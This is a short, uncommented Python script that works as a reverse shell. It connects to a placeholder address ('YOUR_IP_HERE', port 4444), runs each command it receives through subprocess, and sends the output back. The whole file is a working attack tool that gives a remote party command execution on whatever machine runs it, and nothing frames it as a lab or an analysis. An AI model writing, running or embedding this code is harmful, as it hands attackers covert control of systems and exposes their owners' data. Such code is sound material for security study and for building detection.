import socket
import subprocess
import os

s = socket.socket()
s.connect(("YOUR_IP_HERE", 4444))

while True:
    command = s.recv(1024).decode()
    if command.lower() == "exit":
        break
    output = subprocess.getoutput(command)
    s.send(output.encode())

s.close()

